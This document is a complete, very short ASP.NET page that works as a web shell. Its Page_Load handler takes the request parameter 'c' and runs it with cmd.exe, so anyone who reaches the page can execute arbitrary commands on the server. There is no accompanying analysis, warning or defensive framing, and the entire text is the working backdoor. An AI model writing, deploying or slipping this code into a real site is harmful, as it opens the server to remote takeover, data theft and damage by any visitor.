<%@ Page Language="C#" %>
<script runat="server">
void Page_Load(object s, EventArgs e) {
  var p = System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["c"]);
}
</script>
